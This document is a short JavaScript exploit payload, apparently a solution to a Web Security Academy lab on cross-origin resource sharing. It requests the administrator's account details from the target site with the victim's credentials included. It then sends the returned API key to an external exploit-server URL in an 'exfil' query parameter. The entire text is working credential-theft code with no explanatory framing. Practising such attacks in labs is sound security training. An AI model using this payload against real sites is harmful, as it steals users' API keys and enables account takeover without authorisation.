fetch('https://0a06000e03ad45b7812e1ba900ed0003.web-security-academy.net/accountDetails?id=administrator',{credentials:'include'})
.then(r=>r.json())
.then(d=>fetch('https://exploit-0aa7007c039545af812b1a7b011f00f4.exploit-server.net/exfil?key='+encodeURIComponent(d.apikey)));
